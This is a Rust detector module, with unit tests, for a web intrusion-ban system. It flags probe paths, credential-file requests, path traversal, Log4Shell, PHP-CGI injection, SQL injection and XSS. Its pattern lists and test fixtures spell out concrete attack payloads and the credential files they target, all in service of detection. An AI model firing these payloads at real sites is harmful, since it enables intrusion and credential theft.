use std::net::IpAddr;
use std::time::Duration;

use ipnet::IpNet;

use crate::detector::Detector;
use crate::detectors::netkey::source_key;
use crate::http_path::{decode_query, normalize_path_full, split_target, sql_canonical};
use crate::models::{Action, DetectionSignal, EventType, NormalizedEvent};

/// Default prefix paths (`starts_with` on the raw request target).
pub fn default_probe_paths() -> Vec<String> {
    ["/wp-login.php", "/xmlrpc.php", "/.env", "/phpmyadmin", "/wp-admin"]
        .iter()
        .map(|s| s.to_string())
        .collect()
}

/// Default segment patterns: matched case-insensitively anywhere in the path
/// (query excluded, also after one percent-decode), only on a segment
/// boundary — the pattern must start a path segment and be followed by the
/// end of the path or one of `/ . - _ ~`. So `/.git` catches
/// `/kontakt/.git/config` and `/.git-credentials` but not `/.github/` or
/// `/.gitignore-tips`; `/.env` catches `/app/.env.bak` but not `/.environment`.
pub fn default_segment_paths() -> Vec<String> {
    [
        "/.git",
        "/.svn",
        "/.hg",
        "/.env",
        "/.aws",
        "/.ssh",
        "/.DS_Store",
        "/.htpasswd",
        "/vendor/phpunit",
        // 2026-10-22 production review: credential files of developer and
        // AI-agent tooling, Vite dev-server file access (CVE-2025-30208).
        "/.claude",
        "/.docker",
        "/.npmrc",
        "/.netrc",
        "/.pypirc",
        "/.gitconfig",
        "/@fs/",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

/// Default query patterns: case-insensitive substrings looked for in the
/// query string and in the path. Checked on the raw text, after one and two
/// percent-decodes (`%252e%252e%252f` → `%2e%2e%2f` → `../`) and on the
/// SQL-folded form ([`sql_canonical`] of the form-decoded text: `+` = space,
/// `/**/` comments and whitespace runs = one space). Each is an exploit
/// primitive that has no business in a normal URL (pearcmd/peclcmd LFI→RCE,
/// PHP-CGI argument injection, traversal to system files, Log4Shell, SQL
/// injection, reflected XSS).
///
/// The SQL patterns are multi-word on purpose: a shop search or a library
/// catalogue gets plain words (`select`, `union`, even the title "European
/// Union select committee"), so `union select` alone is not a default — only
/// `union select` followed by a typical injection token.
pub fn default_query_patterns() -> Vec<String> {
    [
        "pearcmd",
        "peclcmd",
        "allow_url_include",
        "auto_prepend_file",
        "/etc/passwd",
        "/proc/self/environ",
        "win.ini",
        "..%2f",
        "php://filter",
        "php://input",
        "jndi:",
        // SQL injection (sqlmap and manual probes, 2026-10-22 review).
        "union all select",
        "union distinct select",
        "union select null",
        "union select 0x",
        "union select 1",
        "union select '",
        "union select \"",
        "union select (",
        "union select @@",
        "union select char(",
        "union select concat",
        "union select md5(",
        "extractvalue(",
        "updatexml(",
        "information_schema",
        "concat(0x",
        "sleep(",
        "benchmark(",
        "waitfor delay",
        "dbms_pipe.receive_message(",
        "' or '1'='1",
        "\" or \"1\"=\"1",
        "' or 1=1",
        // Reflected XSS.
        "<script",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

/// Default exact paths (path without query, trailing `/` ignored,
/// case-insensitive): reconnaissance for exposed MCP / OpenAI-compatible LLM
/// endpoints. Exact match only, so `/mcp-news` or `/blog/mcp` never match.
/// Deliberately **not** included: `/.well-known/mcp` and `/llms.txt`
/// (legitimate discovery files AI agents may fetch) and `/sse` (too generic).
pub fn default_exact_paths() -> Vec<String> {
    ["/mcp", "/api/mcp", "/v1/models"].iter().map(|s| s.to_string()).collect()
}

pub use crate::http_path::percent_decode;

/// Default ban for a `query_patterns` hit (6 h). A single SQLi/XSS/LFI
/// token in a query string is weaker evidence than a request for a probe
/// path: search-engine crawlers follow URLs an attacker planted elsewhere
/// (`/catalogsearch/result/?q=…updatexml(…)`), and SQL injection is often
/// sent through residential proxies / mobile CGNAT whose addresses are
/// shared with real users. The ban is still immediate (sqlmap is stopped at
/// its first payload); repeat offenders are lengthened by the scoring
/// engine's recidive policy.
pub const DEFAULT_QUERY_BAN_SECS: u64 = 21_600;

/// Detects HTTP requests to suspicious/probed paths.
///
/// A single hit produces an immediate detection signal. Match kinds:
/// `paths` (prefix, case-sensitive, of the raw target **or** of the
/// normalised path — see [`crate::http_path`] — so `//xmlrpc.php` and
/// `/%78mlrpc.php` match `/xmlrpc.php`), `segment_paths` (segment anywhere
/// in the path), `query_patterns` (substring of the query or of the path,
/// raw / decoded / SQL-folded), `exact_paths`, and a path traversal that
/// climbs above the root (`/cgi-bin/.%2e/.%2e/bin/sh`).
pub struct PathProbeDetector {
    paths: Vec<String>,
    /// Lower-cased segment patterns.
    segment_paths: Vec<String>,
    /// Lower-cased query substrings.
    query_patterns: Vec<String>,
    /// `query_patterns` folded with [`sql_canonical`] (same order).
    query_patterns_folded: Vec<String>,
    /// Lower-cased exact paths without trailing `/`.
    exact_paths: Vec<String>,
    /// Flag a `..` that escapes the document root.
    detect_traversal: bool,
    ban_duration: Duration,
    /// Ban for a `query_patterns` match (path, segment, exact and traversal
    /// matches use `ban_duration`).
    query_ban_duration: Duration,
    /// IPv6 ban prefix (128 = per address, the default here).
    ipv6_prefix: u8,
}

impl PathProbeDetector {
    /// All defaults: prefix, segment, query and exact lists, traversal on;
    /// 72 h bans, 6 h for a query pattern.
    pub fn new() -> Self {
        Self::with_config(default_probe_paths(), Duration::from_secs(259200)) // 72h
            .with_extended_matching(
                default_segment_paths(),
                default_query_patterns(),
                default_exact_paths(),
            )
            .with_traversal_detection(true)
            .with_query_ban_duration(Duration::from_secs(DEFAULT_QUERY_BAN_SECS))
    }

    /// Create with custom prefix paths and ban duration (prefix matching
    /// only; add the other kinds with [`Self::with_extended_matching`] and
    /// [`Self::with_traversal_detection`]). Query-pattern matches use the
    /// same ban until [`Self::with_query_ban_duration`] sets their own.
    pub fn with_config(paths: Vec<String>, ban_duration: Duration) -> Self {
        Self {
            paths,
            segment_paths: Vec::new(),
            query_patterns: Vec::new(),
            query_patterns_folded: Vec::new(),
            exact_paths: Vec::new(),
            detect_traversal: false,
            ban_duration,
            query_ban_duration: ban_duration,
            ipv6_prefix: 128,
        }
    }

    /// Set the segment / query / exact pattern lists (empty list = off).
    pub fn with_extended_matching(
        mut self,
        segment_paths: Vec<String>,
        query_patterns: Vec<String>,
        exact_paths: Vec<String>,
    ) -> Self {
        let clean = |v: Vec<String>| -> Vec<String> {
            let mut out: Vec<String> = Vec::with_capacity(v.len());
            for p in v {
                let p = p.trim().to_lowercase();
                if !p.is_empty() && !out.contains(&p) {
                    out.push(p);
                }
            }
            out
        };
        self.segment_paths = clean(segment_paths);
        self.query_patterns = clean(query_patterns);
        self.query_patterns_folded = self
            .query_patterns
            .iter()
            .map(|p| sql_canonical(p).trim().to_string())
            .collect();
        self.exact_paths = clean(exact_paths)
            .into_iter()
            .map(|p| {
                let t = p.trim_end_matches('/');
                if t.is_empty() { "/".to_string() } else { t.to_string() }
            })
            .collect();
        self
    }

    /// Flag requests whose path climbs above the root with `..` (after one
    /// or two percent-decodes). Off for [`Self::with_config`], on for
    /// [`Self::new`] and the plugin default.
    pub fn with_traversal_detection(mut self, on: bool) -> Self {
        self.detect_traversal = on;
        self
    }

    /// Ban for a `query_patterns` match (see [`DEFAULT_QUERY_BAN_SECS`]).
    pub fn with_query_ban_duration(mut self, d: Duration) -> Self {
        self.query_ban_duration = d;
        self
    }

    /// Ban IPv6 sources as this prefix (0 or 128 = per address).
    pub fn with_ipv6_prefix(mut self, prefix: u8) -> Self {
        self.ipv6_prefix = prefix;
        self
    }

    fn compute_evidence_hash(ip: &IpAddr, path: &str) -> [u8; 32] {
        let input = format!("{ip}:path_probe:{path}");
        *blake3::hash(input.as_bytes()).as_bytes()
    }

    /// Check if the given request path matches any suspicious path.
    /// Uses starts_with to catch sub-paths like `/wp-admin/install.php`.
    fn matches_probe_path(&self, request_path: &str) -> Option<&str> {
        for probe in &self.paths {
            if request_path.starts_with(probe.as_str()) {
                return Some(probe.as_str());
            }
        }
        None
    }

    /// Segment match on a lower-cased path (see [`default_segment_paths`]).
    fn segment_match<'a>(patterns: &'a [String], path_lc: &str) -> Option<&'a str> {
        for pat in patterns {
            let mut from = 0;
            while let Some(pos) = path_lc[from..].find(pat.as_str()) {
                let start = from + pos;
                let end = start + pat.len();
                let starts_segment = pat.starts_with('/') || start == 0 || path_lc.as_bytes()[start - 1] == b'/';
                let ends_ok = pat.ends_with('/')
                    || end == path_lc.len()
                    || matches!(path_lc.as_bytes()[end], b'/' | b'.' | b'-' | b'_' | b'~');
                if starts_segment && ends_ok {
                    return Some(pat.as_str());
                }
                from = start + pat.chars().next().map_or(1, char::len_utf8);
                if from >= path_lc.len() {
                    break;
                }
            }
        }
        None
    }

    /// First query pattern found in any of the plain haystacks or (folded
    /// pattern) in any of the SQL-folded haystacks.
    fn query_pattern_match(&self, plain: &[&str], folded: &[&str]) -> Option<String> {
        for (pat, pat_folded) in self.query_patterns.iter().zip(&self.query_patterns_folded) {
            if plain.iter().any(|h| h.contains(pat.as_str()))
                || (!pat_folded.is_empty()
                    && folded.iter().any(|h| h.contains(pat_folded.as_str())))
            {
                return Some(pat.clone());
            }
        }
        None
    }

    /// Which pattern (and of which kind) matched the request target.
    fn match_target(&self, target: &str) -> Option<(&'static str, String)> {
        let once = normalize_path_full(target, 1);
        if let Some(p) = self
            .matches_probe_path(target)
            .or_else(|| self.matches_probe_path(&once.path))
        {
            return Some(("path", p.to_string()));
        }
        if self.segment_paths.is_empty()
            && self.query_patterns.is_empty()
            && self.exact_paths.is_empty()
            && !self.detect_traversal
        {
            return None;
        }
        let (raw_path, query) = split_target(target);
        let raw_path_lc = raw_path.to_lowercase();
        let once_lc = once.path.to_lowercase();
        // Second decode only when the first one left escapes behind.
        let twice = once
            .path
            .contains('%')
            .then(|| normalize_path_full(target, 2));
        let twice_lc = twice.as_ref().map(|t| t.path.to_lowercase());

        if !self.exact_paths.is_empty() {
            let trimmed = once_lc.trim_end_matches('/');
            let norm = if trimmed.is_empty() { "/" } else { trimmed };
            if let Some(e) = self.exact_paths.iter().find(|e| e.as_str() == norm) {
                return Some(("exact path", e.clone()));
            }
        }
        if !self.segment_paths.is_empty() {
            for hay in [Some(&once_lc), twice_lc.as_ref(), Some(&raw_path_lc)]
                .into_iter()
                .flatten()
            {
                if let Some(m) = Self::segment_match(&self.segment_paths, hay) {
                    return Some(("path segment", m.to_string()));
                }
            }
        }
        if self.detect_traversal
            && (once.escapes_root || twice.as_ref().is_some_and(|t| t.escapes_root))
        {
            return Some(("path traversal", "..".to_string()));
        }
        if !self.query_patterns.is_empty() {
            // Path: raw, decoded once / twice (already resolved).
            let mut plain: Vec<&str> = vec![raw_path_lc.as_str(), once_lc.as_str()];
            if let Some(t) = twice_lc.as_deref() {
                plain.push(t);
            }
            let path_folded = sql_canonical(twice_lc.as_deref().unwrap_or(&once_lc));
            let mut folded: Vec<&str> = vec![path_folded.as_str()];
            // Query: raw, decoded once / twice (`+` kept, the historic
            // behaviour), and form-decoded twice then SQL-folded.
            let (q_raw, q_once, q_twice, q_folded);
            if !query.is_empty() {
                q_raw = query.to_lowercase();
                q_once = percent_decode(&q_raw).to_lowercase();
                q_twice = percent_decode(&q_once).to_lowercase();
                q_folded = sql_canonical(&decode_query(&decode_query(query)));
                plain.extend([q_raw.as_str(), q_once.as_str(), q_twice.as_str()]);
                folded.push(q_folded.as_str());
            }
            if let Some(m) = self.query_pattern_match(&plain, &folded) {
                return Some(("query pattern", m));
            }
        }
        None
    }
}

impl Default for PathProbeDetector {
    fn default() -> Self {
        Self::new()
    }
}

impl Detector for PathProbeDetector {
    fn name(&self) -> &str {
        "path_probe"
    }

    fn process(&self, event: &NormalizedEvent) -> Option<DetectionSignal> {
        // Inspect all HTTP events — a probe to a suspicious path is malicious
        // regardless of whether the server returned 200, 404, or 503.
        match event.event_type {
            EventType::HttpRequest | EventType::Http4xx | EventType::Http5xx => {}
            _ => return None,
        }

        let request_path = event.metadata.get("path")?;
        let (kind, matched) = self.match_target(request_path)?;

        let ip = event.source_ip;
        let subject: IpNet = source_key(ip, self.ipv6_prefix);
        let reason = if kind == "path" {
            format!("Path probe: request to suspicious path '{}' from {}", matched, ip)
        } else {
            format!("Path probe: {kind} '{}' matched in request from {}", matched, ip)
        };
        let evidence_hash = Self::compute_evidence_hash(&ip, &matched);
        let ban = if kind == "query pattern" {
            self.query_ban_duration
        } else {
            self.ban_duration
        };

        Some(DetectionSignal {
            source_ip: subject,
            severity: 200,
            confidence: 0.95,
            reason,
            evidence_hash,
            suggested_action: Action::Ban(ban),
            detector_name: self.name().to_string(),
            timestamp: event.timestamp,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::Utc;
    use std::collections::HashMap;

    fn make_http_event(
        ip: &str,
        path: &str,
        event_type: EventType,
    ) -> NormalizedEvent {
        let mut metadata = HashMap::new();
        metadata.insert("path".to_string(), path.to_string());
        metadata.insert("method".to_string(), "GET".to_string());
        metadata.insert("user_agent".to_string(), "Mozilla/5.0".to_string());
        metadata.insert("status_code".to_string(), "404".to_string());
        NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: ip.parse().unwrap(),
            event_type,
            source_name: "nginx".to_string(),
            raw_line: format!("GET {path} HTTP/1.1"),
            metadata,
        }
    }

    #[test]
    fn wp_login_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/wp-login.php", EventType::Http4xx);
        let signal = det.process(&event).expect("should detect wp-login");
        assert_eq!(signal.severity, 200);
        assert_eq!(signal.confidence, 0.95);
        assert_eq!(
            signal.suggested_action,
            Action::Ban(Duration::from_secs(259200))
        );
        assert!(signal.reason.contains("/wp-login.php"));
    }

    #[test]
    fn env_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("5.6.7.8", "/.env", EventType::Http4xx);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn xmlrpc_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("5.6.7.8", "/xmlrpc.php", EventType::HttpRequest);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn phpmyadmin_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("5.6.7.8", "/phpmyadmin", EventType::Http4xx);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn wp_admin_subpath_triggers_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("5.6.7.8", "/wp-admin/install.php", EventType::Http4xx);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn index_html_no_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/index.html", EventType::HttpRequest);
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn normal_path_no_signal() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/api/v1/users", EventType::HttpRequest);
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn auth_failure_event_ignored() {
        let mut det = PathProbeDetector::new();
        let mut metadata = HashMap::new();
        metadata.insert("path".to_string(), "/wp-login.php".to_string());
        let event = NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: "1.2.3.4".parse().unwrap(),
            event_type: EventType::AuthFailure,
            source_name: "ssh".to_string(),
            raw_line: "test".to_string(),
            metadata,
        };
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn http5xx_also_detected() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/wp-login.php", EventType::Http5xx);
        let signal = det.process(&event);
        assert!(signal.is_some(), "Http5xx probe should be detected");
    }

    #[test]
    fn missing_path_metadata_no_signal() {
        let mut det = PathProbeDetector::new();
        let event = NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: "1.2.3.4".parse().unwrap(),
            event_type: EventType::Http4xx,
            source_name: "nginx".to_string(),
            raw_line: "test".to_string(),
            metadata: HashMap::new(),
        };
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn custom_paths_config() {
        let mut det = PathProbeDetector::with_config(
            vec!["/secret".into(), "/admin".into()],
            Duration::from_secs(3600),
        );
        let event = make_http_event("1.2.3.4", "/secret", EventType::Http4xx);
        let signal = det.process(&event).expect("custom path should trigger");
        assert_eq!(
            signal.suggested_action,
            Action::Ban(Duration::from_secs(3600))
        );
    }

    // --- Phase 10: comprehensive coverage ---

    #[test]
    fn path_is_case_sensitive() {
        let mut det = PathProbeDetector::new();
        // /wp-login.php should match, /WP-LOGIN.PHP should NOT
        let event_lower = make_http_event("1.2.3.4", "/wp-login.php", EventType::Http4xx);
        assert!(det.process(&event_lower).is_some());

        let event_upper = make_http_event("1.2.3.4", "/WP-LOGIN.PHP", EventType::Http4xx);
        assert!(det.process(&event_upper).is_none());
    }

    #[test]
    fn path_with_query_string() {
        let mut det = PathProbeDetector::new();
        // /wp-login.php?action=login starts with /wp-login.php
        let event = make_http_event("1.2.3.4", "/wp-login.php?action=login", EventType::Http4xx);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn path_with_fragment() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/.env.bak", EventType::Http4xx);
        assert!(det.process(&event).is_some()); // starts with /.env
    }

    #[test]
    fn phpmyadmin_subpath() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("1.2.3.4", "/phpmyadmin/index.php", EventType::Http4xx);
        assert!(det.process(&event).is_some());
    }

    #[test]
    fn similar_but_not_matching_path() {
        let mut det = PathProbeDetector::new();
        // /wp-content is NOT /wp-login.php or /wp-admin
        let event = make_http_event("1.2.3.4", "/wp-content/themes/style.css", EventType::HttpRequest);
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn ipv6_path_probe() {
        let mut det = PathProbeDetector::new();
        let event = make_http_event("2001:db8::1", "/wp-login.php", EventType::Http4xx);
        let signal = det.process(&event).expect("should detect");
        assert!(signal.source_ip.addr().to_string().contains("2001:db8"));
    }

    #[test]
    fn multiple_probes_same_ip() {
        let mut det = PathProbeDetector::new();
        // Each probe generates a signal independently (threshold=1)
        let event1 = make_http_event("1.2.3.4", "/wp-login.php", EventType::Http4xx);
        assert!(det.process(&event1).is_some());

        let event2 = make_http_event("1.2.3.4", "/.env", EventType::Http4xx);
        assert!(det.process(&event2).is_some());

        let event3 = make_http_event("1.2.3.4", "/xmlrpc.php", EventType::HttpRequest);
        assert!(det.process(&event3).is_some());
    }

    #[test]
    fn evidence_hash_differs_for_different_paths() {
        let mut det = PathProbeDetector::new();
        let event1 = make_http_event("1.2.3.4", "/wp-login.php", EventType::Http4xx);
        let signal1 = det.process(&event1).unwrap();

        let event2 = make_http_event("1.2.3.4", "/.env", EventType::Http4xx);
        let signal2 = det.process(&event2).unwrap();

        assert_ne!(signal1.evidence_hash, signal2.evidence_hash);
    }

    #[test]
    fn evidence_hash_differs_for_different_ips() {
        let mut det = PathProbeDetector::new();
        let event1 = make_http_event("1.2.3.4", "/wp-login.php", EventType::Http4xx);
        let signal1 = det.process(&event1).unwrap();

        let event2 = make_http_event("5.6.7.8", "/wp-login.php", EventType::Http4xx);
        let signal2 = det.process(&event2).unwrap();

        assert_ne!(signal1.evidence_hash, signal2.evidence_hash);
    }

    #[test]
    fn default_constructor() {
        let det = PathProbeDetector::default();
        assert_eq!(det.name(), "path_probe");
        assert_eq!(det.paths.len(), 5);
        assert_eq!(det.ban_duration, Duration::from_secs(259200));
    }

    #[test]
    fn empty_path_in_metadata() {
        let mut det = PathProbeDetector::new();
        let mut metadata = HashMap::new();
        metadata.insert("path".to_string(), "".to_string());
        let event = NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: "1.2.3.4".parse().unwrap(),
            event_type: EventType::Http4xx,
            source_name: "nginx".to_string(),
            raw_line: "test".to_string(),
            metadata,
        };
        assert!(det.process(&event).is_none());
    }

    #[test]
    fn connection_event_ignored() {
        let mut det = PathProbeDetector::new();
        let event = NormalizedEvent {
            timestamp: Utc::now(),
            source_ip: "1.2.3.4".parse().unwrap(),
            event_type: EventType::ConnectionEvent,
            source_name: "test".to_string(),
            raw_line: "test".to_string(),
            metadata: {
                let mut m = HashMap::new();
                m.insert("path".to_string(), "/wp-login.php".to_string());
                m
            },
        };
        assert!(det.process(&event).is_none());
    }

    // --- 2026-10 hardening: segment / query / exact matching ---

    fn hit(det: &PathProbeDetector, path: &str) -> Option<DetectionSignal> {
        det.process(&make_http_event("100.64.0.9", path, EventType::Http4xx))
    }

    #[test]
    fn segment_paths_match_anywhere_on_boundaries() {
        let det = PathProbeDetector::new();
        for p in [
            "/kontakt/.git/config",
            "/.git/HEAD",
            "/app/.env",
            "/app/.env.bak",
            "/static/.DS_Store",
            "/old/.svn/entries",
            "/x/.aws/credentials",
            "/lib/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            "/a/%2egit/config",
            "/.git-credentials",
        ] {
            let s = hit(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert_eq!(s.detector_name, "path_probe");
        }
        for p in [
            "/.github/workflows",
            "/blog/.gitignore-tips",
            "/docs/.environment",
            "/environment/.envelope",
            "/vendor/phpunits-guide",
            "/wiadomosci/2026/git-i-svn",
        ] {
            assert!(hit(&det, p).is_none(), "{p} must not match");
        }
    }

    #[test]
    fn query_patterns_catch_encoded_traversal_and_exploits() {
        let det = PathProbeDetector::new();
        for p in [
            "/index.php?lang=../../../../../../../../usr/local/lib/php/pearcmd&+config-create+/",
            "/?pagename=templates%252f%252e%252e%252f%252e%252e%252fusr/lib/php/peclcmd",
            "/cgi-bin/php-cgi?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input",
            "/page?file=..%2f..%2fetc%2fpasswd",
            "/page?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd",
            "/dl?f=../../windows/WIN.INI",
            "/search?q=${jndi:ldap://x.example/a}",
            "/x?q=%24%7Bjndi%3Aldap%3A%2F%2Fx%7D",
        ] {
            let s = hit(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(s.reason.contains("query pattern"), "{p}: {}", s.reason);
        }
        for p in [
            "/search?q=etnografia+polska",
            "/cgi-bin/koha/opac-search.pl?q=kw:passwords&sort_by=relevance",
            "/wp-json/batch/v1",
            "/?s=windows+ini+files",
            "/page?ref=../index.html",
        ] {
            assert!(hit(&det, p).is_none(), "{p} must not match");
        }
    }

    #[test]
    fn exact_paths_only_match_exactly() {
        let det = PathProbeDetector::new();
        for p in ["/mcp", "/mcp/", "/MCP", "/api/mcp", "/v1/models", "/v1/models?x=1"] {
            assert!(hit(&det, p).is_some(), "{p} must match");
        }
        for p in [
            "/mcp-news",
            "/blog/mcp",
            "/mcp/tools/list",
            "/.well-known/mcp",
            "/llms.txt",
            "/sse",
            "/v1/models/extra",
        ] {
            assert!(hit(&det, p).is_none(), "{p} must not match");
        }
    }

    #[test]
    fn legacy_with_config_is_prefix_only() {
        let det = PathProbeDetector::with_config(vec!["/secret".into()], Duration::from_secs(60));
        assert!(hit(&det, "/kontakt/.git/config").is_none());
        assert!(hit(&det, "/mcp").is_none());
        assert!(hit(&det, "/x?f=/etc/passwd").is_none());
    }

    #[test]
    fn ipv6_prefix_widens_ban_subject() {
        let det = PathProbeDetector::new();
        let ev = make_http_event("2001:db8:1:2::77", "/.env", EventType::Http4xx);
        assert_eq!(det.process(&ev).unwrap().source_ip.prefix_len(), 128);
        let det = PathProbeDetector::new().with_ipv6_prefix(64);
        assert_eq!(det.process(&ev).unwrap().source_ip.to_string(), "2001:db8:1:2::/64");
    }

    // --- 2026-10-22 production review: normalisation, new defaults ---

    fn kind_of(det: &PathProbeDetector, path: &str) -> Option<String> {
        hit(det, path).map(|s| s.reason)
    }

    #[test]
    fn rewritten_prefix_paths_still_match() {
        // nginx merges slashes and decodes before routing, WordPress serves
        // all of these as /xmlrpc.php.
        let det = PathProbeDetector::new();
        for p in [
            "//xmlrpc.php",
            "/%78mlrpc.php",
            "/./xmlrpc.php",
            "///wp-login.php?action=lostpassword",
            "/wp-includes/../xmlrpc.php",
            "http://node-a.example.org/xmlrpc.php",
        ] {
            let r = kind_of(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(r.contains("suspicious path"), "{p}: {r}");
        }
        // The raw target is still checked too: legacy configured prefixes
        // with encodings keep working.
        let det =
            PathProbeDetector::with_config(vec!["/cgi-bin/.%2e".into()], Duration::from_secs(60));
        assert!(hit(&det, "/cgi-bin/.%2e/.%2e/bin/sh").is_some());
    }

    #[test]
    fn credential_file_probes_are_caught_in_every_encoding() {
        let det = PathProbeDetector::new();
        for p in [
            "/.claude/.credentials.json",
            "/.claude/settings.json",
            "/.claude/settings.local.json",
            "/../.claude/.credentials.json",
            "/../../.claude/settings.json",
            "/%2e%2e%2f.claude%2f.credentials.json",
            "/..%2f.claude%2f.credentials.json",
            "/%2e%2e%2f%2e%2e%2fhome%2fadmin%2f.claude%2f.credentials.json",
            "/%252e%252e%252f.claude%252f.credentials.json",
            "/.docker/config.json",
            "/.npmrc",
            "/.aws/credentials",
            "/.netrc",
            "/%2egitconfig",
            "/%2eenv",
            "/.%65%6e%76.%70%72%6f%64%75%63%74%69%6f%6e",
            "/@fs/etc/passwd?raw??",
            "/@fs/C:/Windows/win.ini",
        ] {
            let r = kind_of(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(
                r.contains("path segment") || r.contains("suspicious path"),
                "{p}: {r}"
            );
        }
        for p in [
            "/.dockerignore-guide",
            "/blog/claude-code-tips",
            "/fs/etc",
            "/npmrc-explained",
            "/@font/x.woff",
        ] {
            assert!(hit(&det, p).is_none(), "{p} must not match");
        }
    }

    #[test]
    fn traversal_above_root_is_caught() {
        let det = PathProbeDetector::new();
        for p in [
            "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh",
            "/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/bin/sh",
            "/icons/../../../../etc/hosts",
            "/static/%252e%252e/%252e%252e/%252e%252e/x",
        ] {
            let r = kind_of(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(r.contains("traversal") || r.contains("pattern"), "{p}: {r}");
        }
        for p in ["/a/b/../c", "/kontakt/./index.html", "/x/..", "/a/..b/c"] {
            assert!(hit(&det, p).is_none(), "{p} must not match");
        }
        let off = PathProbeDetector::new().with_traversal_detection(false);
        assert!(hit(&off, "/icons/../../../../srv/x").is_none());
    }

    #[test]
    fn attack_patterns_are_also_looked_for_in_the_path() {
        let det = PathProbeDetector::new();
        for p in [
            "/index.php/union%20all%20select%20null",
            "/download/..%2fetc/hosts",
            "/search/%3Cscript%3Ealert(1)%3C%2Fscript%3E",
            "/x/%24%7Bjndi:ldap://h.example/a%7D",
        ] {
            let r = kind_of(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(r.contains("query pattern"), "{p}: {r}");
        }
    }

    #[test]
    fn sqli_and_xss_payloads_in_query_are_caught() {
        let det = PathProbeDetector::new();
        for p in [
            // sqlmap against layered navigation (2026-10-22 review).
            "/odziez.html?cat=5%27%20UNION%20ALL%20SELECT%20%27qkvjq%27%2CNULL--%20-",
            "/odziez.html?price=1%20AND%20EXTRACTVALUE(5216%2CCONCAT(0x5c%2C0x71%2C(SELECT%20(ELT(5216%3D5216%2C1)))))",
            "/nawigacja.html?p=1)+UNION+ALL+SELECT+NULL,NULL,NULL--+-",
            "/biwak/uzdatnianie-wody.html?producent=12%22%20AND%20UPDATEXML(1%2CCONCAT(0x2e%2C0x7e)%2C1)--%20x",
            "/items/browse?collection=1/**/UNION/**/SELECT/**/NULL--",
            "/items/browse?sort_field=1%2F*%2A%2Funion%2F**%2Fselect%2F**%2F1,2,3",
            "/node?id=1%20AND%20SLEEP(5)",
            "/node?id=1;WAITFOR%20DELAY%20%270:0:5%27--",
            "/node?id=1%27%20or%20%271%27=%271",
            "/node?id=1'+OR+1=1--",
            "/node?q=1+union+select+0x7171,2",
            "/x?id=1%2527%2520union%2520all%2520select%2520null",
            "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E",
            "/search?q=%3CScRiPt%20src%3D//x.example/a.js%3E",
            "/x?id=(SELECT%20table_name%20FROM%20information_schema.tables)",
        ] {
            let r = kind_of(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(r.contains("query pattern"), "{p}: {r}");
        }
    }

    #[test]
    fn plain_search_words_are_not_sqli() {
        let det = PathProbeDetector::new();
        for p in [
            "/catalogsearch/result/?q=select+union+jacket",
            "/catalogsearch/result/?q=kurtka+select",
            "/catalogsearch/result/index/?q=union+select",
            "/cgi-bin/koha/opac-search.pl?q=european+union+select+committee",
            "/cgi-bin/koha/opac-search.pl?idx=kw&q=union%20select%20committee%20report",
            "/search/node?keys=select+from+where",
            "/items/browse?search=sleep+deprivation&sort_field=added",
            "/items/browse?search=deep+sleep+(2010)",
            "/catalogsearch/result/?q=techy2cegcp7+or+23+pg_sleep+15",
            "/catalogsearch/result/?q=benchmark+2024",
            "/catalogsearch/result/?q=script+writing",
            "/blog/order-by-date/?orderby=date&order=desc",
            "/?s=information+schema",
        ] {
            assert!(
                hit(&det, p).is_none(),
                "{p} must not match: {:?}",
                kind_of(&det, p)
            );
        }
    }

    #[test]
    fn sqlmap_scan_is_banned_by_the_second_request() {
        // ~50 requests in 2 min, all 200: the first is a baseline, the
        // second already carries a payload. One path_probe signal scores
        // 200 × 0.95 = 190 ≥ the default ban threshold of 100.
        let det = PathProbeDetector::new();
        let mk = |p: &str| {
            let mut e = make_http_event("100.64.7.7", p, EventType::HttpRequest);
            e.metadata.insert("status_code".into(), "200".into());
            e
        };
        assert!(det.process(&mk("/odziez.html?cat=5")).is_none());
        let s = det
            .process(&mk(
                "/odziez.html?cat=5%20ORDER%20BY%201--%20-%20UNION%20ALL%20SELECT%20NULL--%20-",
            ))
            .expect("second request must signal");
        assert!(f32::from(s.severity) * s.confidence >= 100.0);
        // Immediate but short: a query-pattern hit bans for 6 h, not 72 h.
        assert_eq!(
            s.suggested_action,
